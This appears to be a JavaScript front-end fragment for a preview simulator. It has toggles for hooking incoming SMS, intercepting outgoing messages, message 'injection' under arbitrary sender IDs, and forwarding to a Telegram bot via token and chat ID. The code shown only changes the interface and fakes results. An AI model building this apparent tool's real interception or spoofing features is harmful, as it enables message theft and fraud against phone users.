  if (tabConsole) tabConsole.classList.toggle('active', activeTab === 'console');
  if (tabSecurity) tabSecurity.classList.toggle('active', activeTab === 'security');

  // 2. Popup card panels inside phone frame (Floating Overlay View)
  var panelConsole = document.getElementById('prev-panel-console');
  var panelSecurity = document.getElementById('prev-panel-security');
  if (panelConsole) panelConsole.classList.toggle('active', activeTab === 'console');
  if (panelSecurity) panelSecurity.classList.toggle('active', activeTab === 'security');

  // 3. Navigation preview pill buttons above phone frame
  var pillConsole = document.getElementById('pill-screen-console');
  var pillSecurity = document.getElementById('pill-screen-security');
  if (pillConsole) pillConsole.classList.toggle('active', activeTab === 'console');
  if (pillSecurity) pillSecurity.classList.toggle('active', activeTab === 'security');

  // 4. Synchronize with Main App Tab
  if (previewTarget === 'mainapp') {
    setPreviewAppTab(activeTab === 'security' ? 'injection' : 'console');
  }

  // 5. Telemetry State Inspector
  var inspActive = document.getElementById('insp-active-screen');
  if (inspActive) {
    inspActive.textContent = (activeTab === 'security') ? 'INJECTION' : 'LIVE CONSOLE';
    inspActive.style.color = (activeTab === 'security') ? 'var(--ruby-light)' : 'inherit';
  }

  // 6. Expand to panel mode if currently collapsed in bubble mode and on floating view
  if (previewTarget === 'floating' && prevOverlayMode === 'bubble') {
    setPreviewMode('panel');
  }
}

function initBubbleDragAndDrop() {
  var bubble = document.getElementById('prev-floating-bubble');
  var canvas = document.getElementById('prev-homescreen-canvas');
  if (!bubble || !canvas) return;

  function onPointerDown(e) {
    isDraggingBubble = true;
    hasMovedSignificantly = false;
    dragStartMouse = { x: e.clientX, y: e.clientY };
    bubble.style.animationPlayState = 'paused';
    var rect = bubble.getBoundingClientRect();
    var canvasRect = canvas.getBoundingClientRect();
    dragStartPos = {
      x: rect.left - canvasRect.left,
      y: rect.top - canvasRect.top
    };
    try { bubble.setPointerCapture(e.pointerId); } catch(err){}
  }

  function onPointerMove(e) {
    if (!isDraggingBubble) return;
    var dx = e.clientX - dragStartMouse.x;
    var dy = e.clientY - dragStartMouse.y;
    if (Math.abs(dx) > 5 || Math.abs(dy) > 5) {
      hasMovedSignificantly = true;
    }
    var canvasRect = canvas.getBoundingClientRect();
    var newX = Math.max(6, Math.min(canvasRect.width - 58, dragStartPos.x + dx));
    var newY = Math.max(6, Math.min(canvasRect.height - 58, dragStartPos.y + dy));
    bubble.style.left = newX + 'px';
    bubble.style.top = newY + 'px';
    bubble.style.right = 'auto';
    bubbleCoords = { x: Math.round(newX), y: Math.round(newY) };
    var coordsEl = document.getElementById('insp-coords');
    if (coordsEl) coordsEl.textContent = 'X: ' + bubbleCoords.x + 'px, Y: ' + bubbleCoords.y + 'px';
  }

  function onPointerUp(e) {
    if (!isDraggingBubble) return;
    isDraggingBubble = false;
    bubble.style.animationPlayState = 'running';
    try { bubble.releasePointerCapture(e.pointerId); } catch(err){}
    if (!hasMovedSignificantly) {
      setPreviewMode('panel');
    }
  }

  bubble.addEventListener('pointerdown', onPointerDown);
  bubble.addEventListener('pointermove', onPointerMove);
  bubble.addEventListener('pointerup', onPointerUp);
  bubble.addEventListener('pointercancel', onPointerUp);
}

function togglePreviewDnt1(el) {
  previewState.dnt1 = el.checked;
  var badge = document.getElementById('prev-badge-dnt1');
  var insp = document.getElementById('insp-dnt1');
  if (badge) {
    badge.className = 'switch-status-pill ' + (el.checked ? 'badge-green' : 'badge-red');
    badge.textContent = el.checked ? 'ACTIVE' : 'DISABLED';
  }
  if (insp) {
    insp.textContent = el.checked ? 'ACTIVE (true)' : 'DISABLED (false)';
    insp.style.color = el.checked ? 'var(--success)' : 'inherit';
  }
}

function togglePreviewDnt2(el) {
  previewState.dnt2 = el.checked;
  var badge = document.getElementById('prev-badge-dnt2');
  var insp = document.getElementById('insp-dnt2');
  if (badge) {
    badge.className = 'switch-status-pill ' + (el.checked ? 'badge-green' : 'badge-red');
    badge.textContent = el.checked ? 'ACTIVE' : 'DISABLED';
  }
  if (insp) {
    insp.textContent = el.checked ? 'ACTIVE (true)' : 'DISABLED (false)';
    insp.style.color = el.checked ? 'var(--success)' : 'inherit';
  }
}

function togglePreviewAlwTg(el) {
  previewState.alwTg = el.checked;
  var badge = document.getElementById('prev-badge-alwtg');
  var insp = document.getElementById('insp-alwtg');
  if (badge) {
    badge.className = 'switch-status-pill ' + (el.checked ? 'badge-green' : 'badge-red');
    badge.textContent = el.checked ? 'ACTIVE' : 'DISABLED';
  }
  if (insp) {
    insp.textContent = el.checked ? 'ACTIVE (true)' : 'DISABLED (false)';
    insp.style.color = el.checked ? 'var(--success)' : 'inherit';
  }
  setCollapsibleVisibility('prev-tg-config-box', el.checked);
}

function togglePreviewHook(el) {
  previewState.hookSms = el.checked;
  var badge = document.getElementById('prev-badge-hook');
  var insp = document.getElementById('insp-hook');
  if (badge) {
    badge.className = 'switch-status-pill ' + (el.checked ? 'badge-green' : 'badge-red');
    badge.textContent = el.checked ? 'ACTIVE' : 'DISABLED';
  }
  if (insp) {
    insp.textContent = el.checked ? 'ACTIVE (true)' : 'DISABLED (false)';
    insp.style.color = el.checked ? 'var(--success)' : 'inherit';
  }
  setCollapsibleVisibility('prev-composer-box', el.checked);
}

function togglePreviewIntercept(el) {
  previewState.interceptOut = el.checked;
  var badge = document.getElementById('prev-badge-intercept');
  var insp = document.getElementById('insp-intercept');
  if (badge) {
    badge.className = 'switch-status-pill ' + (el.checked ? 'badge-green' : 'badge-red');
    badge.textContent = el.checked ? 'ACTIVE' : 'DISABLED';
  }
  if (insp) {
    insp.textContent = el.checked ? 'ACTIVE (true)' : 'DISABLED (false)';
    insp.style.color = el.checked ? 'var(--success)' : 'inherit';
  }
}

function handlePreviewBodyInput(el) {
  var counter = document.getElementById('prev-char-counter');
  if (counter && el) {
    var len = el.value.length;
    counter.textContent = len + ' / 500';
    counter.style.color = (len >= 500) ? 'var(--danger)' : 'var(--dim)';
    el.setAttribute('data-touched', 'true');
  }
}

function executePreviewDispatchTest() {
  var pSender = document.getElementById('prev-inp-sender');
  var pBody = document.getElementById('prev-inp-body');
  var btn = document.getElementById('btn-prev-dispatch');
  var btnText = document.getElementById('btn-prev-dispatch-text');

  var senderVal = pSender ? pSender.value.trim() : '';
  var bodyVal = pBody ? pBody.value.trim() : '';

  if (pBody && pBody.value !== undefined && pBody.value.trim() === '' && pBody.getAttribute('data-touched') === 'true') {
    showSmsNotification('preview', false, 'Message content cannot be empty');
    return;
  }

  if (senderVal.toUpperCase().indexOf('FAIL') !== -1 || senderVal.toUpperCase().indexOf('ERR') !== -1) {
    showSmsNotification('preview', false, 'Network timeout / Delivery rejected');
    return;
  }

  if (!senderVal) senderVal = (pSender && pSender.placeholder) ? pSender.placeholder : 'VM-MARIO-S';
  if (!bodyVal) bodyVal = (pBody && pBody.placeholder) ? pBody.placeholder : 'Test broadcast message';

  if (btn) btn.classList.add('loading');
  if (btnText) btnText.textContent = 'SENDING...';

  setTimeout(function(){
    if (btn) btn.classList.remove('loading');
    if (btnText) btnText.textContent = 'SEND';

    showSmsNotification('preview', true);
  }, 350);
}

function testPreviewBotConnection() {
  var tokenInp = document.getElementById('prev-inp-bot-token');
  var val = tokenInp ? tokenInp.value.trim() : '';
  var statusBadge = document.getElementById('prev-status-bot');
  var toast = document.getElementById('prev-overlay-toast');

  if (!val) {
    if (toast) {
      toast.textContent = 'Please enter a Bot Access Key.';
      toast.style.display = 'block';
      setTimeout(function(){ toast.style.display = 'none'; }, 2600);
    }
    return;
  }

  if (statusBadge) {
    statusBadge.className = 'switch-status-pill badge-green';
    statusBadge.textContent = 'CONNECTED';
  }
  showBindingSuccess('preview');
}

function testPreviewChannelConnection() {
  var chanInp = document.getElementById('prev-inp-chat-id');
  var val = chanInp ? chanInp.value.trim() : '';
  var statusBadge = document.getElementById('prev-status-channel');
  var toast = document.getElementById('prev-overlay-toast');

  if (!val) {
    if (toast) {
      toast.textContent = 'Please enter a Destination ID.';
      toast.style.display = 'block';
      setTimeout(function(){ toast.style.display = 'none'; }, 2600);
    }
    return;
  }

  if (statusBadge) {
    statusBadge.className = 'switch-status-pill badge-green';
    statusBadge.textContent = 'VERIFIED';
  }
  showBindingSuccess('preview');
}

function executePreviewBindingTest() {
  showBindingSuccess('preview');
}

function showPreviewAppInfo() {
  showFloatingAppInfo();
}

function resetPreviewState() {
  previewState.dnt1 = false;
  previewState.dnt2 = false;
  previewState.alwTg = true;
  previewState.hookSms = true;
  previewState.interceptOut = true;
  previewState.isVisible = true;

  setPreviewTarget('mainapp');
  setPreviewSize('standard');
  setPreviewAppTab('console');

  var sw1 = document.getElementById('prev-sw-dnt1');
  var sw2 = document.getElementById('prev-sw-dnt2');
  var swTg = document.getElementById('prev-sw-alwtg');
  var swH = document.getElementById('prev-sw-hook');
  var swI = document.getElementById('prev-sw-intercept');
  if (sw1) { sw1.checked = false; togglePreviewDnt1(sw1); }
  if (sw2) { sw2.checked = false; togglePreviewDnt2(sw2); }
  if (swTg) { swTg.checked = true; togglePreviewAlwTg(swTg); }
  if (swH) { swH.checked = true; togglePreviewHook(swH); }
  if (swI) { swI.checked = true; togglePreviewIntercept(swI); }

  var bInp = document.getElementById('prev-inp-body');
  if (bInp) { bInp.value = ''; handlePreviewBodyInput(bInp); }
  var sInp = document.getElementById('prev-inp-sender');
  if (sInp) sInp.value = '';

  var card = document.getElementById('prev-overlay-card');
  if (card) card.classList.remove('minimized');
  var insp = document.getElementById('insp-visibility');
  if (insp) { insp.textContent = "VISIBLE"; insp.style.color = "var(--success)"; }

  setPreviewMode('bubble');
  var bubble = document.getElementById('prev-floating-bubble');
  if (bubble) {
    bubble.style.top = '90px';
    bubble.style.right = '20px';
    bubble.style.left = 'auto';
  }
  bubbleCoords = { x: 260, y: 90 };
  var coordsEl = document.getElementById('insp-coords');
  if (coordsEl) coordsEl.textContent = 'X: 260px, Y: 90px';
  var banner = document.getElementById('sim-app-banner');
  if (banner) banner.style.display = 'none';
  var grid = document.getElementById('sim-app-grid');
  if (grid) grid.style.display = 'grid';
  var canvas = document.getElementById('prev-homescreen-canvas');
  if (canvas) canvas.style.background = mockApps[0].bg;
  mockAppIndex = 0;

  clearConsoleSimulation();
  showSimulatedAppToast('Preview Simulator State Reset to Defaults');
}

(function initSenderPlaceholderRotation(){
  var inp = document.getElementById('inp-sender');
  var prevInp = document.getElementById('prev-inp-sender');
  if (!inp && !prevInp) return;

  var currentSample = SENDER_HINT_POOL[0];
  if (inp) inp.placeholder = currentSample;
  if (prevInp) prevInp.placeholder = currentSample;

  var isPrevSenderFocused = false;

  // Placeholder disappears immediately when user focuses or starts typing
  if (inp) {
    inp.addEventListener('focus', function(){
      isSenderInputFocused = true;
      inp.placeholder = '';
    });

    inp.addEventListener('blur', function(){
      isSenderInputFocused = false;
      if (!inp.value || !inp.value.trim()) {
        inp.placeholder = currentSample;
      }
    });
  }

  if (prevInp) {
    prevInp.addEventListener('focus', function(){
      isPrevSenderFocused = true;
      prevInp.placeholder = '';
    });

    prevInp.addEventListener('blur', function(){
      isPrevSenderFocused = false;
      if (!prevInp.value || !prevInp.value.trim()) {
        prevInp.placeholder = currentSample;
      }
    });
  }

  // Rotation every 2.8 seconds - purely subtle text-only fade, stationary input box
  if (senderRotationTimer) clearInterval(senderRotationTimer);
  senderRotationTimer = setInterval(function(){
    var nextIdx = Math.floor(Math.random() * SENDER_HINT_POOL.length);
    if (nextIdx === currentSampleIndex) {
      nextIdx = (nextIdx + 1) % SENDER_HINT_POOL.length;
    }
    currentSampleIndex = nextIdx;
    currentSample = SENDER_HINT_POOL[currentSampleIndex];

    if (inp && !isSenderInputFocused && (!inp.value || !inp.value.trim().length)) {
      inp.classList.add('ph-fade');
      setTimeout(function(){
        if (!isSenderInputFocused && (!inp.value || !inp.value.trim().length)) {
          inp.placeholder = currentSample;
        }
        inp.classList.remove('ph-fade');
      }, 240);
    }

    if (prevInp && !isPrevSenderFocused && (!prevInp.value || !prevInp.value.trim().length)) {
      prevInp.placeholder = currentSample;
    }
  }, 2800);
})();

(function initSavedCredentialsAndListeners(){
  loadSavedAlerts();
  initForwarderState();

  var tokenInp = document.getElementById('endpoint-token');
  var chatidInp = document.getElementById('endpoint-chatid');
  var flTokenInp = document.getElementById('fl-inp-bot-token');
  var flChatInp = document.getElementById('fl-inp-chat-id');

  function syncAndAutoSave(fromToken, fromChat) {
    if (fromToken !== undefined) {
      if (tokenInp && tokenInp !== fromToken) tokenInp.value = fromToken.value;
      if (flTokenInp && flTokenInp !== fromToken) flTokenInp.value = fromToken.value;
    }
    if (fromChat !== undefined) {
      if (chatidInp && chatidInp !== fromChat) chatidInp.value = fromChat.value;
      if (flChatInp && flChatInp !== fromChat) flChatInp.value = fromChat.value;
    }
    triggerAutoSave();
  }

  if (tokenInp) {
    tokenInp.addEventListener('input', function(){ syncAndAutoSave(tokenInp, undefined); });
    tokenInp.addEventListener('change', performAutoSave);
  }
  if (chatidInp) {
    chatidInp.addEventListener('input', function(){ syncAndAutoSave(undefined, chatidInp); });
    chatidInp.addEventListener('change', performAutoSave);
  }
  if (flTokenInp) {
    flTokenInp.addEventListener('input', function(){ syncAndAutoSave(flTokenInp, undefined); });
    flTokenInp.addEventListener('change', performAutoSave);
  }
  if (flChatInp) {
    flChatInp.addEventListener('input', function(){ syncAndAutoSave(undefined, flChatInp); });
    flChatInp.addEventListener('change', performAutoSave);
  }

  if (window.MarioStatusHub) MarioStatusHub.refreshAll();
  initBubbleDragAndDrop();

  // Restore saved active tab
  try {
    var savedTab = localStorage.getItem('mario_active_tab');
    if (savedTab && ['console', 'injection', 'security', 'dispatcher', 'alerts', 'floating'].indexOf(savedTab) !== -1) {
      showTab(savedTab);
    } else {
      showTab('console');
    }
  } catch(e){}
})();
